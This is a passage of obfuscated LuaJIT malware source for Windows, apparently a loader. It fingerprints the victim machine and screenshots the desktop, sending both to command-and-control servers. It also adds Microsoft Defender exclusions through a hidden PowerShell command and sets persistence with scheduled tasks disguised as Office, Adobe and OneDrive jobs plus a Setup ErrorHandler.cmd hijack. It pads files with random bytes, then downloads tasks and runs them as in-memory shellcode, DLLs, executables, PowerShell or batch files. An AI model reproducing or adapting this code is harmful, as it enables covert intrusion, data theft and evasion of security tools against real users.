    if Z.RegOpenKeyExW(O.cast("HKEY",2147483650),p("Software\\Microsoft\\Cryptography"),0,e.bor((-207777- -791189)-452315,256),t)==0 then
        if Z.RegQueryValueExW(t[(-60401- -412646)+-352245],p("MachineGuid"), nil, nil,O.cast("void*",P),U)==0 then
            return((I(P)):gsub("-","")):upper()
        end
    end
    return "-1"
end
local function F(t,P,U,c,w,K)
    local N= function(O)
        local e,t=O[#O],""
        for P=1,#e,1 do
            t=t..e[O[P]]
        end
        return t
    end
    local D= function(O)
        local e=""
        for t=1,#O/2,1 do
            e=e..O[#O/2+O[t]]
        end
        return e
    end
    U=U or ""
    local G=O.new("uchar[4096]")
    local M=O.new("ulong[1]")
    local X=O.new("ulong[1]")
    local u=O.new("ulong[1]",O.sizeof(X))
    local y=""
    local j,Y,E=((-617552- -755683)+-992621)- -854570,-981476- -981476,-258879- -258879
    if w then
        j=443
        Y=8388608
    end
    local b=Z.InternetOpenW(p(R),0, nil, nil,-650095-((-266028- -582482)-966549))
    if b~= nil then
        local w=Z.InternetConnectW(b,p(t),j, nil, nil,3,0,0)
        if w~= nil then
            local t=Z.HttpOpenRequestW(w,p(c),p(P), nil, nil, nil,Y,0)
            if t~= nil then
                if K~= nil then
                    K=p(K)
                    E=-1
                end
                if Z.HttpSendRequestW(t,K,E,O.cast("void*",U),#U) then
                    Z.HttpQueryInfoW(t,e.bor(19,535997374-((-106914+-262480)+-504144)),X,u, nil)
                    while Z.InternetReadFile(t,G,O.sizeof(G)-1,M) and M[0]~=0 do
                        y=y..O.string(O.cast("char*",G),M[-322238- -322238])
                    end
                end
                Z.InternetCloseHandle(t)
            end
            Z.InternetCloseHandle(w)
        end
        Z.InternetCloseHandle(b)
    end
    return y,X[0]
end
local function Q(O)
    local t= function(O)
        local e,t=O[#O],""
        for P=1,#e,1 do
            t=t..e[O[P]]
        end
        return t
    end
    return O:gsub("%%(%x%x)", function(O)
        return string.char(tonumber(O,16))
    end)
end
local function k(O,e)
    local P= function(O)
        local e=""
        for t=1,#O/2,1 do
            e=e..O[#O/2+O[t]]
        end
        return e
    end
    return O:gsub("([^%w])", function(O)
        local P= function(O)
            local e=""
            for t=1,#O/2,1 do
                e=e..O[#O/2+O[t]]
            end
            return e
        end
        if e[O] then
            return O
        end
        return string.upper(string.format("%%%02x",string.byte(O)))
    end)
end
local function n(O)
    local t= function(O)
        local e=""
        for t=1,#O/2,1 do
            e=e..O[#O/2+O[t]]
        end
        return e
    end
    O=O or ""
    local e={}
    O=O:gsub("#(.*)$", function(O)
        e.fragment=O
        return ""
    end)
    O=O:gsub("^([%w][%w%+%-%.]*)%:", function(O)
        e.scheme=O:lower()
        return ""
    end)
    O=O:gsub("%?(.*)", function(O)
        local P= function(O)
            local e=""
            for t=1,#O/2,1 do
                e=e..O[#O/2+O[t]]
            end
            return e
        end
        e.query=O
        return ""
    end)
    O=O:gsub("^//([^/]*)", function(O)
        e.host=O
        return ""
    end)
    e.path=O:gsub("([^/]+)", function(O)
        return k(Q(O),N)
    end)
    return e
end
local function W()
    local e= function(O)
        local e=""
        for t=1,#O/2,1 do
            e=e..O[#O/2+O[t]]
        end
        return e
    end
    local O={}
    for e=1,math.random(5,20),1 do
        O[e]=string.char(math.random(-796086- -796183,122))
    end
    return table.concat(O)
end
local function OR()
    local e= function(O)
        local e,t=O[#O],""
        for P=1,#e,1 do
            t=t..e[O[P]]
        end
        return t
    end
    local O=(debug.getinfo(1,"S"))["source"]
    if O~= nil then
        return O:sub(2)
    end
    return ""
end
local function eR()
    local U= function(O)
        local e=""
        for t=1,#O/2,1 do
            e=e..O[#O/2+O[t]]
        end
        return e
    end
    local P= function(O)
        local e,t=O[#O],""
        for P=1,#e,1 do
            t=t..e[O[P]]
        end
        return t
    end
    local e=0
    local t=O.new("void*[1]")
    if Z.OpenProcessToken(O.C["GetCurrentProcess"](),8,t) then
        local c=O.new("TOKEN_ELEVATION[1]")
        local w=O.new("ulong[1]",O.sizeof("TOKEN_ELEVATION"))
        if Z.GetTokenInformation(t[0],20,c,O.sizeof(c[0]),w) then
            e=c[0]["TokenIsElevated"]
        end
        O.C["CloseHandle"](t)
    end
    return e==1
end
local function tR()
    local P= function(O)
        local e,t=O[#O],""
        for P=1,#e,1 do
            t=t..e[O[P]]
        end
        return t
    end
    local O= false
    local t=Z.InternetOpenW( nil,-262695- -262696, nil, nil,0)
    if t~= nil then
        local U=Z.InternetOpenUrlW(t,p("https://www.microsoft.com"), nil,0,e.bor(2147483648,2097152),0)
        if U~= nil then
            O= true
            Z.InternetCloseHandle(U)
        end
        Z.InternetCloseHandle(t)
    end
    return O
end
local function PR(O)
    local t= function(O)
        local e=""
        for t=1,#O/2,1 do
            e=e..O[#O/2+O[t]]
        end
        return e
    end
    return O:find("[\\/]") and true or false
end
local function UR(O,e,t)
    local P= function(O)
        local e,t=O[#O],""
        for P=1,#e,1 do
            t=t..e[O[P]]
        end
        return t
    end
    return Z.CopyFileW(p(O),p(e),t)
end
local function cR(O,e)
    local t={}
    local P="().%+-*?[]^$"
    if e== nil then
        e="%s"
    elseif e:find(P,1, true) then
        e="%"..e
    end
    local U="[^"..(e.."]+")
    for O in string.gmatch(O,U) do
        table.insert(t,O)
    end
    return t
end
local function wR()
    local b= function(O)
        local e,t=O[#O],""
        for P=1,#e,1 do
            t=t..e[O[P]]
        end
        return t
    end
    local E= function(O)
        local e=""
        for t=1,#O/2,1 do
            e=e..O[#O/2+O[t]]
        end
        return e
    end
    local t=O.C["GetDC"]( nil)
    local P=O.C["GetCurrentObject"](t,7)
    local U=O.new("BITMAP[1]")
    local c=O.new("BITMAPFILEHEADER[1]")
    local w=O.new("BITMAPINFOHEADER[1]")
    local K=O.new("BITMAPINFO[1]")
    O.fill(c,O.sizeof(c[0]))
    O.fill(w,O.sizeof(w[-428108+(((977751+(-1675953- -141827))+1354487)-370004)]))
    O.fill(K,O.sizeof(K[0]))
    O.fill(U,O.sizeof(U[0]))
    O.C["GetObjectW"](P,O.sizeof(U[0]),U)
    local G=U[0]["bmWidth"]
    local M=U[0]["bmHeight"]
    O.C["DeleteObject"](P)
    c[0]["bfType"]=O.cast("ushort",e.bor(string.byte("B"),e.lshift(string.byte("M"),(-119687- -509750)-390055)))
    c[0]["bfOffBits"]=O.sizeof(c[0])+O.sizeof(w[0])
    w[0]["biSize"]=O.sizeof(w[0])
    w[(-1039603- -631199)- -408404]["biBitCount"]=-963824- -963848
    w[0]["biCompression"]=-911045-(-843015+(-337355- -269325))
    w[0]["biPlanes"]=1
    w[0]["biWidth"]=G
    w[0]["biHeight"]=M
    K[(-63526+-444453)- -507979]["bmiHeader"]=w[0]
    local X=(e.band(((-1239471- -591624)+647871)*G+31,e.bnot(31))/8)*M
    local u=O.new("uchar*[1]")
    local R=O.C["CreateCompatibleDC"](t)
    local y=O.C["CreateDIBSection"](t,K,0,O.cast("void**",u), nil,0)
    local j=O.C["GetSystemMetrics"](76)
    local Y=O.C["GetSystemMetrics"](77)
    O.C["SelectObject"](R,y)
    O.C["BitBlt"](R,0,0,G,M,t,j,Y,13369376)
    local Z=O.string(O.cast("char*",c),O.sizeof(c[0]))..(O.string(O.cast("char*",w),O.sizeof(w[0]))..O.string(O.cast("char*",u[0]),X))
    O.C["DeleteDC"](R)
    O.C["ReleaseDC"]( nil,t)
    O.C["DeleteObject"](y)
    return Z
end
local function KR()
    local O= function(O)
        local e,t=O[#O],""
        for P=1,#e,1 do
            t=t..e[O[P]]
        end
        return t
    end
    return I(Z.BrandingFormatString(p("%WINDOWS_LONG%")))
end
local function GR()
    local e= function(O)
        local e=""
        for t=1,#O/2,1 do
            e=e..O[#O/2+O[t]]
        end
        return e
    end
    if O.arch=="x64" then
        return O.arch
    else
        local t=O.new("bool[1]", false)
        if O.C["IsWow64Process"](O.C["GetCurrentProcess"](),t) and t then
            return "x64"
        else
            return "x86"
        end
    end
end
local function MR(e)
    local U= function(O)
        local e,t=O[#O],""
        for P=1,#e,1 do
            t=t..e[O[P]]
        end
        return t
    end
    local P= function(O)
        local e=""
        for t=1,#O/2,1 do
            e=e..O[#O/2+O[t]]
        end
        return e
    end
    local t=io.open(e,"rb+")
    if t~= nil then
        local e=t:seek("end")
        if(e/1024)/1024<100 then
            local e=945825-(-30009- -974810)
            local c=O.new("char[?]",e)
            local w=O.new("void*[1]")
            if Z.CryptAcquireContextW(w, nil, nil,1,-160202- -160202) then
                for K=1,1024*math.random(750,-601898- -602922),1 do
                    if Z.CryptGenRandom(w[68494+(-713917- -645423)],e,c) then
                        t:write(O.string(c,e))
                    end
                end
                Z.CryptReleaseContext(w[0],0)
            end
        end
        t:close()
    end
end
function main()
    local a= function(O)
        local e,t=O[#O],""
        for P=1,#e,1 do
            t=t..e[O[P]]
        end
        return t
    end
    local f= function(O)
        local e,t=O[#O],""
        for P=1,#e,1 do
            t=t..e[O[P]]
        end
        return t
    end
    local w="lua51.dll"
    local G,M=pcall(O.load,w)
    local R=O.C["GetConsoleWindow"]()
    if R~= nil then
        O.C["ShowWindow"](R,O.C["SW_HIDE"])
    end
    Z=m()
    if q() then
        return
    end
    math.randomseed(os.time())
    local E=string.format("schtasks /create /sc daily /st %02d:%02d /f",math.random(10,14),math.random(0,59))
    local b={"OfficeClickToRunTask";"AdobeGCInvoker";"OneDriveStandaloneUpdater","CCleanerSkipUAC"}
    local N={["Root"]=(l())["location"],["Temp"]=T();["AppData"]=L(26);["Desktop"]=L(0)}
    local I=(-116681- -517862)-401180
    local d=s(F(u[-385168- -385169],u[2], nil,"GET", false, nil)) or{}
    while true do
        local M= false
        repeat
            M=tR()
            if not M then
                O.C["Sleep"](5000)
            end
        until M
        if I==1 and next(d)== nil then
            d=s(F(u[1],u[2], nil,"GET", false, nil)) or{}
        end
        local R=o()
        local m=U(t("loaderId="..(y..("&guid="..(R..("&computer="..(H()..("&user="..(r()..("&query="..((d.query or-305042- -305041)..("&country="..((d.countryCode or-1)..("&city="..((d.city or-227417- -227416)..("&timezone="..((d.timezone or-1)..("&os="..(KR()..(" "..GR())))))))))))))))))),Y))
        local T=wR()
        local q="Content-Type: multipart/form-data; boundary=z0kts53dxj8rqcb346sxzoqdf1fato"
        local Q="--z0kts53dxj8rqcb346sxzoqdf1fato\r\n"..("Content-Type: application/octet-stream\r\n"..("Content-Disposition: form-data; name=\"file\"; filename=\"hbi8qkb789530356q5z16nl2thjg8cvr2ic139y0i8mslk78xcwshg5exnl8ueajuyx7gg4bka42jvjv7xhysirqo7eskxjt2\"\r\n\r\n"..(T..("\r\n--z0kts53dxj8rqcb346sxzoqdf1fato\r\n"..("Content-Type: application/json\r\n"..("Content-Disposition: form-data; name=\"data\"\r\n\r\n"..("{\"data\": \""..(m.."\"}\r\n--z0kts53dxj8rqcb346sxzoqdf1fato--\r\n"))))))))
        local k={["host"]= nil;["secure"]= false}
        local RR= nil
        for O=1,#K,1 do
            local e=n(K[O])
            if e.host~= nil then
                local O=e.scheme=="https"
                RR=s(F(e.host,"/api/"..U(j),Q,"POST",O,q))
                if RR~= nil then
                    k.host=e.host
                    k.secure=O
                    break
                end
            end
        end
        if RR== nil then
            for O=-923138- -923139,#X,1 do
                local e=s(F(X[O],"/",D,"POST", true,"Content-Type: application/json")) or{}
                if next(e)~= nil and e.result~= nil then
                    local O=S(e.result)
                    local t=n(O)
                    if t.host~= nil then
                        local O=t.scheme=="https"
                        RR=s(F(t.host,"/api/"..U(j),Q,"POST",O,q))
                        if RR~= nil then
                            k.host=t.host
                            k.secure=O
                        end
                    end
                    break
                end
            end
        end
        local jR=L(((-669190- -614300)+-44742)+99637)
        if RR~= nil and type(RR.error)~="string" then
            local O=io.open(jR..(R..".json"),"wb")
            if O~= nil then
                O:write(A(RR))
                O:close()
            end
        elseif RR== nil then
            local O=io.open(jR..(R..".json"),"rb")
            if O~= nil then
                RR=s(O:read("*a"))
                O:close()
                if RR== nil then
                    return
                end
            else
                return
            end
        elseif type(RR.error)=="string" then
            return
        end
        local YR=OR()
        local ZR=(l())["filepath"]
        if type(RR.loader)=="string" then
            RR.loader=s(P(c(RR.loader),Y))
            if I==1 then
                local P="\""..((C(ZR))["name"].."\"")
                if RR.loader["bypass_defender"]==1 then
                    g("powershell \"Start-Process"..(" <#"..(W()..("#> "..("powershell"..(" <#"..(W()..("#> "..("-Verb"..(" <#"..(W().."#> runAs\" -WindowStyle hidden -Argument 'Add-MpPreference -ExclusionPath $env:SystemDrive -ExclusionExtension .exe, .dll -Force'")))))))))),0)
                end
                if RR.loader["persistence"]==1 then
                    local O=L(28)
                    local e=O..(t(y,Y)..("\\"..(t(y,Y)..".exe")))
                    if G then
                        local e=O..(t(y,Y)..("\\"..w))
                        if not h(e) then
                            x(e)
                            if UR(w,e, true) then
                                end
                        end
                    end
                    if(ZR:lower()):find("rundll32.exe$") then
                        if arg[1]~= nil then
                            local e=cR(arg[1],",")
                            if#e==2 then
                                local P=e[1]
                                local U=e[2]
                                local c=O..(t(y,Y)..("\\"..((C(P))["name"]..(C(P))["ext"])))
                                if not h(c) then
                                    x(c)
                                    if UR(P,c, true) then
                                        i(c,128)
                                        MR(c)
                                    end
                                end
                            end
                        end
                    else
                        if not h(e) then
                            x(e)
                            if UR(ZR,e, true) then
                                i(e,-327497- -327625)
                                MR(e)
                            end
                        end
                    end
                    if#YR==0 then
                        if(ZR:lower()):find("rundll32.exe$") then
                            if arg[-936624- -936625]~= nil then
                                local e=O..(t(y,Y)..("\\"..((C(currentDllPath))["name"]..(C(currentDllPath))["ext"])))
                                local P=cR(arg[-131752- -131753],",")
                                if#P==2 then
                                    local O=P[(-1126939- -231248)- -895693]
                                    g(E..(" /tn "..(b[math.random(1,#b)]..("_"..(t(y,Y)..(" /tr \""..("rundll32 '"..(e..("',"..(O.."\""))))))))),0)
                                end
                            end
                        else
                            g(E..(" /tn "..(b[math.random(1,#b)]..("_"..(t(y,Y)..(" /tr "..("\""..(e.."\""))))))),0)
                        end
                    else
                        local P=O..(t(y,Y)..("\\"..((C(YR))["name"]..(C(YR))["ext"])))
                        if not h(P) then
                            x(P)
                            if UR(YR,P, true) then
                                g(E..(" /tn "..(b[math.random(1,#b)]..("_"..(t(y,Y)..(" /tr \"\""..(e..("\" \""..(P.."\"\"")))))))),0)
                                if eR() then
                                    local O="C:\\Windows\\Setup\\Scripts\\ErrorHandler.cmd"
                                    x(O)
                                    local t=io.open(O,"wb")
                                    if t~= nil then
                                        local O="start /min cmd /c \"\""..(e..("\" \""..(P.."\"\"")))
                                        t:write(O)
                                        t:close()
                                        g(E.." /tn Setup /tr \"C:/Windows/System32/oobe/Setup.exe\" /rl highest",-899716- -899716)
                                    end
                                end
                            end
                        end
                    end
                end
                if#YR==0 then
                    if RR.loader["autorun"]==1 then
                        if not B() then
                            J(ZR, nil)
                        end
                        g(E..(" /tn "..(P..(" /tr "..("\""..(ZR.."\""))))),-284129- -284129)
                    end
                    if RR.loader["hide"]==1 then
                        i(ZR,7)
                    end
                else
                    if not PR(YR) then
                        YR=N.Root..YR
                    end
                    if RR.loader["autorun"]==1 then
                        if not B() then
                            J(ZR,YR)
                        end
                        g(E..(" /tn "..(P..(" /tr \"\""..(ZR..("\" \""..(YR.."\"\"")))))),0)
                    end
                    if RR.loader["hide"]==1 then
                        i(YR,7)
                    end
                end
                if RR.loader["tablet"]["status"] and not(RR.loader["autorun"]==1) then
                    O.C["MessageBoxW"]( nil,p(RR.loader["tablet"]["text"]), nil,e.bor(16,262144))
                end
            end
        end
        if type(RR.tasks)=="string" then
            RR.tasks=s(P(c(RR.tasks),Y))
            for c,w in pairs(RR.tasks) do
                if w.file_name~= nil and(w.file_path~= nil and w.link~= nil) then
                    local c=n(w.link)
                    if c.host~= nil and c.path~= nil then
                        local K=c.scheme=="https"
                        local G=C(w.file_name)
                        if G.name~="" and G.ext~="" then
                            local M=N.Temp..t(G.name..G.ext,Y)
                            if not h(M) or w.relaunch==(-890661+-41202)+931864 then
                                if c.query~= nil then
                                    c.query="?"..c.query
                                end
                                local X,u=F(c.host,c.path..(c.query or ""), nil,"GET",K, nil)
                                if u>=200 and u<400 then
                                    local c,K=pcall(P,X,Y)
                                    K=c and K or X
                                    if K~= nil and K~="" then
                                        local P=io.open(M,"w")
                                        if P~= nil then
                                            P:close()
                                        end
                                        local c=G.ext:lower()
                                        if c==".bin" then
                                            local t=O.new("uchar[?]",#K)
                                            for O=(-805296+-72382)- -877679,#K,1 do
                                                t[O-1]=string.byte(K,O)
                                            end
                                            local P="x86"
                                            for O=(986844+(-2026311- -790643))- -248824,O.sizeof(t)/O.sizeof("uchar")-3,1 do
                                                if t[O]==72 and(t[O+1]==131 and t[O+(-475291- -475293)]==236) then
                                                    P="x64"
                                                    break
                                                end
                                            end
                                            if O.arch==P then
                                                local P=O.C["VirtualAlloc"]( nil,O.sizeof(t),e.bor(4096,-881258- -889450),4)
                                                if P~= nil then
                                                    O.copy(P,t,O.sizeof(t)/O.sizeof("uchar"))
                                                    local e=O.new("ulong[1]")
                                                    if Z.VirtualProtect(P,O.sizeof(t),32,e) then
                                                        local U=Z.CreateThread( nil,0,O.cast("LPTHREAD_START_ROUTINE",P), nil,0, nil)
                                                        if U~= nil then
                                                            Z.WaitForSingleObject(U,4294967295)
                                                            Z.VirtualProtect(P,O.sizeof(t),e[0],e)
                                                            O.fill(P,O.sizeof(t),0)
                                                            O.C["VirtualFree"](P,0,32768)
                                                            O.C["CloseHandle"](U)
                                                        end
                                                    end
                                                end
                                            end
                                        else
                                            local e=N[w.file_path]..w.file_name
                                            x(e)
                                            if h(e) then
                                                i(e,128)
                                            end
                                            local t=io.open(e,"wb")
                                            if t~= nil then
                                                if w.pump["status"] then
                                                    local e=w.pump["size"]*1048576
                                                    if#K<e then
                                                        local P=1024
                                                        local U=O.new("char[?]",P)
                                                        local c=O.new("void*[1]")
                                                        if Z.CryptAcquireContextW(c, nil, nil,1,0) then
                                                            for e=1,w.pump["size"]*1024+#K/1024,1 do
                                                                if Z.CryptGenRandom(c[0],P,U) then
                                                                    t:write(O.string(U,P))
                                                                end
                                                            end
                                                            Z.CryptReleaseContext(c[0],0)
                                                        else
                                                            t:seek("set",e+#K)
                                                            t:write("0")
                                                        end
                                                    end
                                                end
                                                t:seek("set",0)
                                                t:write(K)
                                                t:close()
                                                if w.hide==1 then
                                                    i(e,2)
                                                end
                                                if c:find("%.luac?$") then
                                                    if w.start==1 then
                                                        if not(ZR:lower()):find("rundll32.exe$") then
                                                            g("\""..(ZR..("\" "..("\""..(e.."\"")))),0)
                                                        else
                                                            pcall(dofile,e)
                                                        end
                                                    end
                                                elseif c==".exe" then
                                                    if w.autorun==1 then
                                                        local O="\""..((C(e))["name"].."\"")
                                                        g(E..(" /tn "..(O..(" /tr "..("\""..(e.."\""))))),0)
                                                    end
                                                    if w.start==1 then
                                                        g("\""..(e..("\" "..("\""..(U(j).."\"")))),0)
                                                    end
                                                elseif c==".dll" then
                                                    if w.start==1 then
                                                        if w.dll_loader["type"]=="LoadLibrary" then
                                                            local t=v(e)
                                                            if O.arch==t then
                                                                local t=V(e)
                                                                if t~= nil and w.dll_loader["func"]~= nil then
                                                                    local e=O.cast("void (__stdcall*)(void*, void*, char*, int)",z(t,w.dll_loader["func"]))
                                                                    if e~= nil then
                                                                        e( nil, nil,O.cast("char*",U(j)),0)
                                                                    end
                                                                end
                                                            end
                                                        elseif w.dll_loader["type"]=="Rundll32" and w.dll_loader["func"]~= nil then
                                                            g("rundll32 \""..(e..("\","..(w.dll_loader["func"]..(" \""..(U(j).."\""))))),0)
                                                        end
                                                    end
                                                    if w.autorun==1 then
                                                        if w.dll_loader["type"]=="Rundll32" and w.dll_loader["func"]~= nil then
                                                            local O="\""..((C(e))["name"].."\"")
                                                            g(E..(" /tn "..(O..(" /tr \""..("rundll32 '"..(e..("',"..(w.dll_loader["func"].."\""))))))),0)
                                                        end
                                                    end
                                                elseif c==".ps1" then
                                                    if w.start==1 then
                                                        g("powershell -WindowStyle Hidden -ExecutionPolicy Bypass -File \""..(e.."\""),-389942- -389942)
                                                    end
                                                elseif c==".bat" or c==".cmd" then
                                                    if w.start==1 then
                                                        g("cmd /c \""..(e.."\""),0)
                                                    end
                                                end
                                            end
                                        end
                                        if k.host~= nil then
                                            local O=U(t("taskId="..(w.id..("&country="..(d.countryCode or(619751-(((-1164618- -590435)- -786250)- -347324))-60361))),Y))
                                            F(k.host,"/task/"..U(j),"{\"data\":\""..(O.."\"}"),"POST",k.secure,"Content-Type: application/json")
                                        end
                                    end
                                end
                            end
                        end
                    end
                end
            end
        end
        if RR.loader["relaunch"]["status"] then
            for e=-756631- -756632,RR.loader["relaunch"]["time"],1 do
                O.C["Sleep"](1000)
            end
        else
            break
        end
        I=I+((-282310- -211014)+(-109431- -180728))
    end
end
main()
